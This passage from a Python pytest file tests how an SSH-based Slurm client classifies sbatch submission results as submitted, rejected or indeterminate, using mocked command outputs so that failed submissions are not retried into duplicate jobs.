        TestRemoteSbatchOutcomeClassification._prep(
            client,
            ("", "", 0),
            side_effect=TransportTimeoutError("SSH command on h timed out"),
        )

        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file("/r/x.sh")

    def test_in_place_wrapper_still_returns_none_on_rejection(self, client):
        TestRemoteSbatchOutcomeClassification._prep(
            client, ("", "sbatch: error: invalid partition", 1)
        )

        assert client.slurm.submit_remote_sbatch_file("/r/x.sh") is None


_SBATCH_PATHS = ["uploaded", "file-uploaded", "file-remote", "in-place"]


class TestSbatchAnswerRule:
    """One rule for what sbatch answered, on every SSH sbatch path.

    A ``Submitted batch job <id>`` line means the job exists, whatever the
    exit code: sbatch killed by a signal after slurmctld accepted the job
    exits 137. A rejection needs a non-zero exit and an ``sbatch: error:``
    line. Anything else may hide a queued job, so it is indeterminate, never
    "rejected" (which the workflow runner retries, duplicating the job).
    """

    @staticmethod
    def _submit(client, tmp_path, path, answer):
        if path == "in-place":
            TestRemoteSbatchOutcomeClassification._prep(client, answer)
            return client.slurm.submit_remote_sbatch_file("/r/x.sh")
        TestCommandTimeouts._sbatch_ok(client)
        client.slurm.execute_slurm_command = Mock(return_value=answer)
        if path == "uploaded":
            return client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j")
        script = tmp_path / "job.sh"
        if path == "file-uploaded":
            script.write_text("#!/bin/bash\n")
        return client.slurm.submit_sbatch_file(str(script))

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    def test_reported_job_id_wins_over_a_nonzero_exit(self, client, tmp_path, path):
        client.slurm.logger = Mock()

        job = self._submit(
            client, tmp_path, path, ("Submitted batch job 123\n", "", 137)
        )

        assert job is not None
        assert job.job_id == "123"
        warning = str(client.slurm.logger.warning.call_args)
        assert "137" in warning and "123" in warning

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    @pytest.mark.parametrize(
        "answer",
        [
            ("", "Killed\n", 137),
            ("", "", 1),
            ("", "bash: line 1: sbatch: command not found\n", 127),
            ("", "", 0),
            ("unexpected output\n", "", 0),
            ("sbatch: error: exit 0 is not a rejection\n", "", 0),
            ("", "srun: error: not sbatch's own line\n", 1),
        ],
        ids=[
            "killed",
            "bare-exit-1",
            "not-found",
            "empty-exit-0",
            "unparsable-exit-0",
            "error-line-exit-0",
            "other-error-line",
        ],
    )
    def test_no_job_id_and_no_rejection_is_indeterminate(
        self, client, tmp_path, path, answer
    ):
        with pytest.raises(SbatchIndeterminateError, match="a job may exist"):
            self._submit(client, tmp_path, path, answer)

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    def test_nonzero_exit_with_an_sbatch_error_line_is_a_rejection(
        self, client, tmp_path, path
    ):
        answer = ("", "sbatch: error: invalid partition specified: x\n", 1)

        assert self._submit(client, tmp_path, path, answer) is None
